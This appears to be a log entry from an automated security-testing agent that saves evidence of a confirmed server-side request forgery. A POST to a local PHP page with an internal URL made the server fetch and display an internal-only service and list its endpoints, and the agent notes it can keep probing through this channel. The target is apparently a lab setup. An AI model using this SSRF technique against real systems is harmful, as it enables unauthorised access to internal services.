# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","command":"POST http://127.0.0.1:8081/sku_url.php  url=http://127.0.0.1:4455/","evidence_content":"主体: http://127.0.0.1:8081/sku_url.php (PHP 8.0.30, Apache 2.4.56)。动作: POST 表单 url=http://127.0.0.1:4455/。观测: 200, 响应新增 \u003ch2\u003eFetched SKU Model\u003c/h2\u003e 并回显内部服务页面 \"SKU Model Service is running on port 4455\"，列出内部端点 http://127.0.0.1:4455/sku_transfer、/sku_validation、/sku_process (POST, data=JPG 文件)。控制含义: sku_url.php 为服务端 URL 抓取器(SSRF), 可读取仅内网可达的 SKU 模型服务, 后续可继续经此通道探测内部端点。","identifier":"ssrf_sku_url_confirmed","tool_call_id":"call_00_vw6ek4kEUaQS5adDd0uH7650"}
```

